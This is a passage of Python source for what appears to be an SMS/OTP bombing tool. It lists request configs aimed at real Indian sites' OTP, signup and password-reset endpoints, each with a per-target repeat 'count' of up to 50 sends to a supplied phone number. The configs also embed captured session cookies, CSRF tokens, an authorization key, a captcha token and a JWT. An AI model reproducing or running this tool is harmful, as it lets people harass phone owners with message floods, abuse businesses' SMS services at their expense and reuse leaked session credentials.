            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": "same-site",
            "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"
        },
        "data": lambda phone: json.dumps({"mobile_no": phone}),
        "count": 1
    },
    
    {
        "url": "https://auth.mamaearth.in/v1/auth/initiate-signup",
        "method": "POST",
        "headers": {
            "accept": "*/*",
            "accept-language": "en-GB,en-US;q=0.9,en;q=0.8",
            "content-type": "application/json;charset=UTF-8",
            "isweb": "true",
            "origin": "https://mamaearth.in",
            "priority": "u=1, i",
            "referer": "https://mamaearth.in/",
            "sec-ch-ua": '"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"',
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": "same-site",
            "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"
        },
        "data": lambda phone: json.dumps({"mobile": phone, "referralCode": ""}),
        "count": 10
    },
    
    {
        "url": "https://www.coverfox.com/otp/send/",
        "method": "POST",
        "headers": {
            "accept": "*/*",
            "accept-language": "en-GB,en-US;q=0.9,en;q=0.8",
            "content-type": "application/x-www-form-urlencoded",
            "cookie": "vt_home_visited=Yes; IS_YAHOO_NATIVE=False; landing_page_url=\"https://www.coverfox.com/\"; tracker=6f8b6312ab8e3039ed01a0c5dae0fd73; sessionid=xtymjyfi87nat0xp09g1qx0xrms9cu9l; _ga_M60LBYV2SK=GS1.1.1715591814.1.0.1715591814.0.0.0; _gid=GA1.2.190999011.1715591815; _gat_gtag_UA_236899531_1=1; _dc_gtm_UA-45524191-1=1; _ga=GA1.1.1812460515.1715591815; _ga_L1DCK356RJ=GS1.1.1715591815.1.0.1715591815.0.0.0; AWSALB=6d3J4OZjP7N26858oPfNJvxuA5e3ePcOVmaoC9PO/iRqTj3NW3qhAozavPMDSCULtHgwKjUjMmxQgqjFpUsHnDB9PYDrC8DP9V+EfrFfNsLKVTndTrLIZpCou0zd; _uetsid=8c899110110911efbeba7dac0ce54265; _uetvid=8c8aa560110911ef9e9c35a1a2c7d25c; _fbp=fb.1.1715591818489.212380246",
            "origin": "https://www.coverfox.com",
            "priority": "u=1, i",
            "referer": "https://www.coverfox.com/user-login/",
            "sec-ch-ua": '"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"',
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": "same-origin",
            "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
            "x-requested-with": "XMLHttpRequest"
        },
        "data": lambda phone: f"csrfmiddlewaretoken=5YvA2IoBS6KRJrzV93ysh0VRRvT7CagG3DO7TPu5TwZ9161xVWsEsHzL6mYfvnIA&contact={phone}",
        "count": 5
    },
    
    {
        "url": "https://www.woodenstreet.com/index.php?route=account/forgotten_popup",
        "method": "POST",
        "headers": {
            "accept": "*/*",
            "accept-language": "en-GB,en-US;q=0.9,en;q=0.8",
            "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
            "cookie": "PHPSESSID=g2toohfnh12nevqm9ugvai7vb2; utm_campaign_id=1406; source=Google; skip_mobile=true; _gcl_aw=GCL.1715593865.EAIaIQobChMIs-WXkq2KhgMVeaRmAh3JQgNHEAAYASAAEgKOVPD_BwE; _gcl_au=1.1.645456708.1715593865; _gid=GA1.2.2020750747.1715593866; _gac_UA-62640150-1=1.1715593866.EAIaIQobChMIs-WXkq2KhgMVeaRmAh3JQgNHEAAYASAAEgKOVPD_BwE; _uetsid=515109b0110e11ef924e1f3875a02587; _uetvid=515ae710110e11ef8666217de75f3cf9; _ga=GA1.1.358917175.1715593866; _fbp=fb.1.1715593868299.1718531847; login_modal_shown=yes; G_ENABLED_IDPS=google; _ga_WYJWZGFQ0J=GS1.1.1715593867.1.0.1715593882.45.0.0; modal_shown=yes",
            "origin": "https://www.woodenstreet.com",
            "priority": "u=1, i",
            "referer": "https://www.woodenstreet.com/?utm_source=Google&utm_medium=cpc&utm_campaign=14220867988&cid=EAIaIQobChMIs-WXkq2KhgMVeaRmAh3JQgNHEAAYASAAEgKOVPD_BwE&pl=&kw=wooden%20street&utm_adgroup=125331114403&gad_source=1&gclid=EAIaIQobChMIs-WXkq2KhgMVeaRmAh3JQgNHEAAYASAAEgKOVPD_BwE",
            "sec-ch-ua": '"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"',
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": "same-origin",
            "token": "",
            "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
            "x-requested-with": "XMLHttpRequest"
        },
        "data": lambda phone: f"token=&firstname=Aartd&telephone={phone}&pincode=110086&city=NORTH+WEST+DELHI&state=DELHI&cxid=NTUxOTE0&email=hdftysdrt%40gmail.com&password=%40Abvdthfuj&pagesource=onload&redirect2=&login=2&userput_otp=",
        "count": 5
    },
    
    {
        "url": "https://gomechanic.app/api/v2/send_otp",
        "method": "POST",
        "headers": {
            "Accept": "*/*",
            "Accept-Language": "en-GB,en-US;q=0.9,en;q=0.8",
            "Authorization": "725ea1b774c3558a8ec01a8405334a6e50e1e822d9549d84b36a1d3bb9478a27",
            "Connection": "keep-alive",
            "Content-Type": "application/json",
            "Origin": "https://gomechanic.in",
            "Referer": "https://gomechanic.in/",
            "Sec-Fetch-Dest": "empty",
            "Sec-Fetch-Mode": "cors",
            "Sec-Fetch-Site": "cross-site",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
            "sec-ch-ua": '"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"',
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"'
        },
        "data": lambda phone: json.dumps({"number": phone, "source": "website", "random_id": "K6z9b"}),
        "count": 50
    },
    
    {
        "url": "https://homedeliverybackend.mpaani.com/auth/send-otp",
        "method": "POST",
        "headers": {
            "accept": "application/json, text/plain, */*",
            "accept-language": "en",
            "client-code": "vulpix",
            "content-type": "application/json",
            "origin": "https://www.lovelocal.in",
            "priority": "u=1, i",
            "referer": "https://www.lovelocal.in/",
            "sec-ch-ua": '"Chromium";v="124", "Google Chrome";v="124", "Not-A/Brand";v="99"',
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": "cross-site",
            "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"
        },
        "data": lambda phone: json.dumps({"phone_number": phone, "role": "CUSTOMER"}),
        "count": 50
    },
    
    {
        "url": "https://www.tyreplex.com/includes/ajax/gfend.php",
        "method": "POST",
        "headers": {
            "Accept": "application/json, text/javascript, */*; q=0.01",
            "Accept-Language": "en-GB,en-US;q=0.9,en;q=0.8",
            "Connection": "keep-alive",
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
            "Cookie": "PHPSESSID=t2p0nhdq0lr9urakmratq4nd1o; _gcl_au=1.1.1418022926.1715621870; _gid=GA1.2.1238691204.1715621871; _gat_UA-144475494-1=1; gads=ID=f63744b23745a70c:T=1715621871:RT=1715621871:S=ALNI_MZBf13VT4bNVBfKOHbiZhJ3r9u5yA; gpi=UID=00000e1a8fc4f354:T=1715621871:RT=1715621871:S=ALNI_MYs8bPQMcoLAM5g-TX_h9lYl29HMA; __eoi=ID=8128f50e3278b1a5:T=1715621871:RT=1715621871:S=AA-AfjYrJcEbaBWGnMYqCRZith_o; dyn_cookie=true; v_type_id=3; _ga=GA1.2.110565510.1715621871; utm_source=Direct; firstUTMParamter=Direct#null#null; lastUTMParamter=Direct#null#null; landing_url=https://www.tyreplex.com/login; la_abbr=LOGIN; la_abbr_d=Login Page; la_c=login; la_default_city_id=1630; la_default_pincode=110001; la_default_pincode_display=110001, New Delhi; la_load_more_after_records=8; la_ajax_load_more_records=8; la_match_v_variants=; pv_abbr=LOGIN; pv_abbr_d=Login Page; pv_c=login; pv_default_city_id=1630; pv_default_pincode=110001; pv_default_pincode_display=110001, New Delhi; pv_load_more_after_records=8; pv_ajax_load_more_records=8; pv_match_v_variants=; _fbp=fb.1.1715621882325.2109963301; _ga_K6EJPW0E8D=GS1.1.1715621871.1.1.1715621890.41.0.0; city_id=1630; default_city_id=1630; pincode=110086; manual_city_selected=1",
            "Origin": "https://www.tyreplex.com",
            "Referer": "https://www.tyreplex.com/login",
            "Sec-Fetch-Dest": "empty",
            "Sec-Fetch-Mode": "cors",
            "Sec-Fetch-Site": "same-origin",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
            "X-Requested-With": "XMLHttpRequest",
            "sec-ch-ua": '"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"',
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"'
        },
        "data": lambda phone: f"perform_action=sendOTP&mobile_no={phone}&action_type=order_login",
        "count": 1
    },
    
    {
        "url": "https://www.licious.in/api/login/signup",
        "method": "POST",
        "headers": {
            "accept": "*/*",
            "accept-language": "en-GB,en-US;q=0.9,en;q=0.8",
            "content-type": "application/json",
            "cookie": "source=website; nxt=eyJjaXBoZXJ0ZXh0IjoiNmtJWEowNHA0VnRLQ3Faa0NudDBOR2R2SVpLWllmV3RSWkVpMW9DUFkxcz0iLCJpdiI6IjI3NmU4MmJiNGViMTYzN2JiNzdlMWE0NWJlODlmNmUyIiwic2FsdCI6ImIxOWQ3N2I3MzdjMDI0ODg1NjI1ZDUwOTVmZjg5M2ZjYzQyOGZjZTFjMGEzYzc0MjRmNmJiNGFjY2Q3MDJhMTAwNzNiNTIyYTU5MGFmNWJkN2ZjNTYxZTIxOGI4MzgzZDk5NTJiNzRjNGM1ZGU0NGY4ZDM3YzhmOWYyYmRmMzBiM2JhYWFlZTY3YjEwY2U3MjM3MGQ0ZThhZTkzMmMxMTlhZTM5ZGI3MzViZGEwMjgwMzY3NzlkYzllMzI0MDljYmNmOWNhYzA1NmVlNjI0NWQ5NDU2ZDIwMWEyOWYwMjNjNDI4MGI0MjBhYjY4YmNkZGY0YzJjYjQ4YmQ1ZGUwMzYwNzQwOTRhNmYxMTI5NWI1ZDU3MDM5ZWQyZmZhMTQ0ZjFmYTBiOGQ1ZTE1OTQ4ZjYxYTA0OWQ5NjllYTc1ZDY5MmU3MWIyMmRlZDhiOGVlMThlYzU0MDY1NmY2ZjE4ODY1MmY5YWQ1OGMxYjFmMjk4MDNlODg2YjZkOWY0OTIwYjUzOGMwOTY5YTM4MGFjMjQzZjMxNGQzYjM1ZTg1MWI3MDRiYTI0MjI4ZDM1YzE4ODE5YTZmYjliYzA4NTkwMWY3MGUxM2ZjMmJkYTk4Njc2ZGI3OWEzNmFjNDc4ZGE1YzdhYTA2MWJlMmFiOTJhNTYxYmU2ZTA5NDQ2MmI5NjQwIiwiaXRlcmF0aW9ucyI6OTk5fQ==; _gid=GA1.2.1985917922.1715943256; _gcl_au=1.1.1244050996.1715943259; _gat=1; _ga_YN0TX18PEE=GS1.1.1715943268.1.0.1715943268.0.0.0; _ga=GA1.1.972140952.1715943256; WZRK_G=fd462bffc0674ad3bdf9f6b7c537c6c7; WZRK_S_445-488-5W5Z=%7B%22p%22%3A1%2C%22s%22%3A1715943284%2C%22t%22%3A1715943283%7D",
            "origin": "https://www.licious.in",
            "priority": "u=1, i",
            "referer": "https://www.licious.in/",
            "sec-ch-ua": '"Google Chrome";v="125", "Chromium";v="125", "Not.A/Brand";v="24"',
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": "same-origin",
            "serverside": "false",
            "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
            "x-csrf-token": ""
        },
        "data": lambda phone: json.dumps({"phone": phone, "captcha_token": None}),
        "count": 3
    },
    
    {
        "url": "https://api.gopaysense.com/users/otp",
        "method": "POST",
        "headers": {
            "accept": "*/*",
            "accept-language": "en-GB,en-US;q=0.9,en;q=0.8",
            "content-type": "application/json",
            "cookie": "WZRK_G=466bfb3ffeed42af94539ddb75aab1a3; WZRK_S_8RK-99W-485Z=%7B%22p%22%3A1%2C%22s%22%3A1716292040%2C%22t%22%3A1716292041%7D; _ga=GA1.2.470062265.1716292041; _gid=GA1.2.307457907.1716292041; _gat_UA-96384581-2=1; _fbp=fb.1.1716292041396.1682971378; _uetsid=e4457600176711efbd4505b1c7173542; _uetvid=e445bdd0176711efbe4db167d99f3d78; _ga_4S93MBNNX8=GS1.2.1716292043.1.0.1716292052.51.0.0; _ga_F7R96SWGCB=GS1.1.1716292040.1.1.1716292052.0.0.0",
            "origin": "https://www.gopaysense.com",
            "priority": "u=1, i",
            "referer": "https://www.gopaysense.com/",
            "sec-ch-ua": '"Google Chrome";v="125", "Chromium";v="125", "Not.A/Brand";v="24"',
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": "same-site",
            "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"
        },
        "data": lambda phone: json.dumps({"phone": phone}),
        "count": 10
    },
    
    {
        "url": "https://apinew.moglix.com/nodeApi/v1/login/sendOTP",
        "method": "POST",
        "headers": {
            "accept": "application/json, text/plain, */*",
            "accept-language": "en-GB,en-US;q=0.9,en;q=0.8",
            "access-control-allow-methods": "GET, POST, PUT, DELETE",
            "content-type": "application/json",
            "cookie": "AMCVS_1CEE09F45D761AFF0A495E2D%40AdobeOrg=1; AMCV_1CEE09F45D761AFF0A495E2D%40AdobeOrg=179643557%7CMCIDTS%7C19865%7CMCMID%7C58822726746254564151447357050729602323%7CMCAAMLH-1716898290%7C12%7CMCAAMB-1716898290%7CRKhpRz8krg2tLO6pguXWp5olkAcUniQYPHaMWWgdJ3xzPWQmdj0y%7CMCOPTOUT-1716300690s%7CNONE%7CvVersion%7C5.5.0; s_cc=true; user_sid=s%3ATQ0qv4hLT153wuEftXkOFpeoaD4f3RcC.Pf2awi603%2BgCd0vFyqddzywhbtBrgq77GVj9pyt7DLA; _gcl_aw=GCL.1716293504.EAIaIQobChMIqN7yuduehgMVXCSDAx3VPw8_EAAYASAAEgLhQPD_BwE; AMP_TOKEN=%24NOT_FOUND; _gid=GA1.2.1283593062.1716293508; _gat_UA-65947081-1=1; _ga_V1GYNRLK0T=GS1.1.1716293509.1.0.1716293509.60.0.0; _fbp=fb.1.1716293510686.1114094958; _ga=GA1.2.1383706961.1716293508; _gac_UA-65947081-1=1.1716293517.EAIaIQobChMIqN7yuduehgMVXCSDAx3VPw8_EAAYASAAEgLhQPD_BwE; _gcl_au=1.1.1857621863.1716293504.492344148.1716293509.1716293517; gpv_V9=moglix%3Asignup%20form; s_nr=1716293519104-New; s_sq=%5B%5BB%5D%5D",
            "origin": "https://www.moglix.com",
            "priority": "u=1, i",
            "sec-ch-ua": '"Google Chrome";v="125", "Chromium";v="125", "Not.A/Brand";v="24"',
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": "same-site",
            "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"
        },
        "data": lambda phone: json.dumps({"email": "", "phone": phone, "type": "p", "source": "signup", "buildVersion": "DESKTOP-7.3", "device": "desktop"}),
        "count": 7
    },
    
    {
        "url": "https://oxygendigitalshop.com/graphql",
        "method": "POST",
        "headers": {
            "accept": "*/*",
            "accept-language": "en-GB,en-US;q=0.9,en;q=0.8",
            "content-type": "application/json",
            "cookie": "PHPSESSID=kpqtnpvmdp4k43tcgdopos8e88; _gcl_au=1.1.309357057.1716293827; _clck=1gmll5w%7C2%7Cfly%7C0%7C1602; _ga=GA1.2.1318673831.1716293828; _gid=GA1.2.1588528699.1716293829; _gat_UA-179241331-1=1; _fbp=fb.1.1716293829956.1718674954; private_content_version=09b3c0c64a967be3c44ffa5b45edc234; _ga_M4N3E3FN0Z=GS1.1.1716293827.1.1.1716293856.31.0.0; _clsk=c5rolk%7C1716293857454%7C4%7C1%7Ci.clarity.ms%2Fcollect",
            "origin": "https://oxygendigitalshop.com",
            "priority": "u=1, i",
            "referer": "https://oxygendigitalshop.com/my-account",
            "sec-ch-ua": '"Google Chrome";v="125", "Chromium";v="125", "Not.A/Brand";v="24"',
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": "same-origin",
            "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"
        },
        "data": lambda phone: json.dumps({"operationName": "sendRegistrationOtp", "variables": {"email_or_otp": f"+91{phone}", "isResend": False, "token": "03AFcWeA47pl14PFJtz3PaIyTLlRVG0gBdqirpf5kuLCM3Ue63bo30D5xtt3OngezeoBlB3kVH6x8AtyIRK-K6_WOXHx4W4bGNY4803bh8kpzibb2hUbjPTE780Kr1Gh7fVuZvTtsS-osUhhLAWsc3H8Fp3JFnFQi3u4gtZ_ARIQtzAUWp9p8Qt4nDsrM2fwtX9uC0SYz78n1EEXoIstjuEedvgPGsC7xqnwWBwySpW2tAGvVYIQzk6uloXuCUM9CLogsdYPt5_8G437Em9CO-I1SmQCyniCF0UDzfYGUl8pzIBSbWLzZdj4DvFkVHOHytFd6UvjqjTyuoT2RQI-KKXI9wJDGXwtbQOakjRLKE-SymDCD0k6GPQvjNJcbqhk-NMVckwSHLP3muLKQRI9EBKB4t3IjTCHoVyPMF0eLg4J5raYeukU0b0rwoOCoDs7_5uyLCc8qzIBh6LHywWirQJ-m1HvNyfsOvBX-d8_bWT7MIPKFflQfd_DnZKDyrFrRRMVQKiXeSVIRhEAZDIJul5f7Ns-t5isfYOU8-dcANSC1VJeMSPZBkXtKKvSXXYM9vtc7V59nhPyv7LU5v_wpZ2KwOHj7dybDeVr2ELZARDI1tc_NMxZy9HMrLuGhscKa1kSy29v0tpBqtU-l7vIB-1qLT-G3kxHJE4fdv9TL973FPzbEpz03wusN5YomS0hv31VhRPr-qDHBzmj-O1gyPxlEhPkNSPuiPwg"}, "query": "mutation sendRegistrationOtp($token: String!, $email_or_otp: String!, $isResend: Boolean!) {\n  sendRegistrationOtp(token: $token, value: $email_or_otp, is_resend: $isResend)\n}\n"}),
        "count": 7
    },
    
    {
        "url": "https://prod-auth-api.upgrad.com/apis/auth/v5/registration/phone",
        "method": "POST",
        "headers": {
            "accept": "application/json, text/plain, */*",
            "accept-language": "en-GB,en-US;q=0.9,en;q=0.8",
            "client": "web",
            "content-type": "application/json",
            "course": "general-interest",
            "origin": "https://www.upgrad.com",
            "priority": "u=1, i",
            "referer": "https://www.upgrad.com/",
            "referrer": "https://www.google.com/",
            "sec-ch-ua": '"Google Chrome";v="125", "Chromium";v="125", "Not.A/Brand";v="24"',
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": "same-site",
            "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
            "utm_campaign": "IND_ACQ_WEB_Google_BSearch_All_All_All_Brand_ROI",
            "utm_content": "Brand_Longtail",
            "utm_medium": "BSearch",
            "utm_source": "Google",
            "utm_term": "upgrad online education"
        },
        "data": lambda phone: json.dumps({"phoneNumber": f"+91{phone}"}),
        "count": 10
    },
    
    {
        "url": "http://www.pinknblu.com/v1/auth/generate/otp",
        "method": "POST",
        "headers": {
            "Accept": "application/json, text/javascript, */*; q=0.01",
            "Accept-Language": "en-GB,en-US;q=0.9,en;q=0.8",
            "Connection": "keep-alive",
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
            "Cookie": "laravel_session=eyJpdiI6IlBkMkhkZnN3NWpmSE9vQ3Q2VUlyTXc9PSIsInZhbHVlIjoiWHZQTE1HYmhyUTljcWk1NVhyN3hUUkZvYituYzVHclA5NHZ4RHlvaEJNcnNIdENIUmJ6RVNnbjU2bEh5YUE4VVExRzZnRjArK01ZWm4yRmFmZGtobXY0aUw2ZEVaVk1takZKSSt1OW8wcGt6NmZKT1hcL3FlaTd1WjhaemNKXC9tQSIsIm1hYyI6ImRiNTViNjJhZjRjNTE4MWFjMTE4OGYxNWU3M2ExZTAyM2Q3OGVhYTY1NjVhNGY0ZWI3MDQ5YmVjM2M1MGNiYTAifQ%3D%3D; _ga=GA1.1.173966415.1716892374; _gcl_au=1.1.1212519590.1716892374; _fbp=fb.1.1716892385789.994456642; _ga_S6S2RJNH92=GS1.1.1716892373.1.1.1716892425.0.0.0; _ga_8B7LH5VE3Z=GS1.1.1716892374.1.1.1716892425.0.0.0",
            "Origin": "http://www.pinknblu.com",
            "Referer": "http://www.pinknblu.com/",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
            "X-Requested-With": "XMLHttpRequest"
        },
        "data": lambda phone: f"_token=HvvCsMqCY6poDB4GYPd2DJxewZ6H6TWPMHt8hfEV&country_code=%2B91&phone={phone}",
        "count": 50
    },
    
    {
        "url": "https://auth.udaan.com/api/otp/send?client_id=udaan-v2",
        "method": "POST",
        "headers": {
            "accept": "*/*",
            "accept-language": "en-IN",
            "content-type": "application/x-www-form-urlencoded;charset=UTF-8",
            "cookie": "_gid=GA1.2.390459560.1717491496; sid=OF6ijMUYe94BAJPF2m5KGXveYuKyBSVwv+8eUiBFoetQsOwBEf29e+ZR5RacCERPDWwsGifGpzmIdknNx7TaCkm4; mp_a67dbaed1119f2fb093820c9a14a2bcc_mixpanel=%7B%22distinct_id%22%3A%20%22%24device%3A18fa628beb42fc6-0b4da1b51d2b74-26001c51-100200-18fa628beb42fc6%22%2C%22%24device_id%22%3A%20%2218fa628beb42fc6-0b4da1b51d2b74-26001c51-100200-18fa628beb42fc6%22%2C%22%24search_engine%22%3A%20%22google%22%2C%22%24initial_referrer%22%3A%20%22https%3A%2F%2Fwww.google.com%2F%22%2C%22%24initial_referring_domain%22%3A%20%22www.google.com%22%2C%22mps%22%3A%20%7B%7D%2C%22mpso%22%3A%20%7B%22%24initial_referrer%22%3A%20%22https%3A%2F%2Fwww.google.com%2F%22%2C%22%24initial_referring_domain%22%3A%20%22www.google.com%22%7D%2C%22mpus%22%3A%20%7B%7D%2C%22mpa%22%3A%20%7B%7D%2C%22mpu%22%3A%20%7B%7D%2C%22mpr%22%3A%20%5B%5D%2C%22__mpap%22%3A%20%5B%5D%7D; _gat_gtag_UA_180706540_1=1; WZRK_S_8R9-67W-W75Z=%7B%22p%22%3A1%7D; _ga_VDVX6P049R=GS1.1.1717491507.1.0.1717491507.0.0.0; _ga=GA1.1.393162471.1716479639",
            "origin": "https://auth.udaan.com",
            "priority": "u=1, i",
            "referer": "https://auth.udaan.com/login/v2/mobile?cid=udaan-v2&cb=https%3A%2F%2Fudaan.com%2F_login%2Fcb&v=2",
            "sec-ch-ua": '"Google Chrome";v="125", "Chromium";v="125", "Not.A/Brand";v="24"',
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": "same-origin",
            "traceparent": "00-db9fd114c85d50d740faf1697fafe008-10128c0be7778059-00",
            "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
            "x-app-id": "udaan-auth"
        },
        "data": lambda phone: f"mobile={phone}",
        "count": 3
    },
    
    {
        "url": "https://xylem-api.penpencil.co/v1/users/register/64254d66be2a390018e6d348",
        "method": "POST",
        "headers": {
            "sec-ch-ua": '"Google Chrome";v="125", "Chromium";v="125", "Not.A/Brand";v="24"',
            "sec-ch-ua-mobile": "?0",
            "client-version": "300",
            "Authorization": "Bearer",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
            "Content-Type": "application/json",
            "Accept": "application/json, text/plain, */*",
            "Referer": "https://www.xylem.live/",
            "randomId": "bfc4e54e-1873-48cc-823e-40d401d9dbb4",
            "client-id": "64254d66be2a390018e6d348",
            "client-type": "WEB",
            "sec-ch-ua-platform": '"Windows"'
        },
        "data": lambda phone: json.dumps({"mobile": phone, "countryCode": "+91", "firstName": "Anant Ambani"}),
        "count": 50
    },
    
    {
        "url": "https://www.nobroker.in/api/v1/account/user/otp/send?otpM=true",
        "method": "POST",
        "headers": {
            "accept": "*/*",
            "accept-language": "en-GB,en-US;q=0.9,en;q=0.8",
            "baggage": "sentry-environment=production,sentry-release=02102023,sentry-public_key=826f347c1aa641b6a323678bf8f6290b,sentry-trace_id=5631cb3b0d6c45f7bbe6cad72d259956",
            "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
            "cookie": "cloudfront-viewer-address=60.243.56.169%3A50469; cloudfront-viewer-country=IN; cloudfront-viewer-latitude=12.89960; cloudfront-viewer-longitude=80.22090; headerFalse=false; isMobile=false; deviceType=web; js_enabled=true; nbcr=bangalore; nbpt=RENT; nbSource=www.google.com; nbMedium=organic; nbCampaign=https%3A%2F%2Fwww.google.com%2F; _fbp=fb.1.1717523419577.584874862107093753; __zlcmid=1M6mlnN1oPHJHpz; _gcl_au=1.1.1317100846.1717523446; moe_uuid=066d95a8-7171-4415-bb99-8c3208dd358a; _gid=GA1.2.1017913527.1717523447; _gat_UA-46762303-1=1; nbDevice=desktop; mbTrackID=f80f8a7ed66e49bd94ecb36eb4ec1231; JSESSION=a00e843f-c089-4974-bf93-187b368b5fd6; _ga=GA1.2.1392560530.1717523447; _ga_BS11V183V6=GS1.1.1717523448.1.0.1717523449.0.0.0; SPRING_SECURITY_REMEMBER_ME_COOKIE=RE5nY1B6emFITDNROURiK3Q3bGUxZz09OmVhNHhhMmFtdGtYK3lCU0d3VVZFelE9PQ; nbccc=ce1dab2af6f44009bd5b52e763f82eb6; loggedInUserStatus=new; _f_au=eyJhbGciOiJSUzI1NiJ9.eyJhdWQiOiJodHRwczovL2lkZW50aXR5dG9vbGtpdC5nb29nbGVhcGlzLmNvbS9nb29nbGUuaWRlbnRpdHkuaWRlbnRpdHl0b29sa2l0LnYxLklkZW50aXR5VG9vbGtpdCIsImV4cCI6MTcxNzUyNzA5NSwiaWF0IjoxNzE3NTIzNDk1LCJpc3MiOiJub2Jyb2tlci1maXJlYmFzZUBuby1icm9rZXIuaWFtLmdzZXJ2aWNlYWNjb3VudC5jb20iLCJzdWIiOiJub2Jyb2tlci1maXJlYmFzZUBuby1icm9rZXIuaWFtLmdzZXJ2aWNlYWNjb3VudC5jb20iLCJ1aWQiOiI4YTlmODVjMzhmZTQzNWFhMDE4ZmU0NjBiYWUwMGE1NCJ9.MrM3GFgrPEXnRagMOJDt6qUWkJDGts7uqpGV_o9fp9GHhyxYEnfwglMuc_tjA0wUFi79z376sLUIhVB8RsFHmueWEkxFRhaWcHXpj0CoiwYrKfY-h1PlxxwK6CiqFj0KXlcF21y_bulFwdBGtJzRY4vsYIdDpZI5eIv9wZip2e1i8aQXrHrcQNaZBcnI8a9kyelHeaSsQrkLKcX1ujan-beemsh4H0InDVLTGlYgXKgnQZlN5Ee5eZjlASbwYu7UdkHhanQN9XSJNqPyG2P7gGuN3Ma8z3_WXcslVcAzO0kJqozOAg3eyuqkPVttvliYZf4Hw5as-NbtXDI6mqvZ2A; _ud_check=true; _ud_basic=true; _ud_login=true; _ga_SQ9H8YK20V=GS1.1.1717523447.1.1.1717523496.11.0.502991464",
            "origin": "https://www.nobroker.in",
            "priority": "u=1, i",
            "referer": "https://www.nobroker.in/",
            "sec-ch-ua": '"Google Chrome";v="125", "Chromium";v="125", "Not.A/Brand";v="24"',
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": "same-origin",
            "sentry-trace": "5631cb3b0d6c45f7bbe6cad72d259956-8b4734b3007bc507",
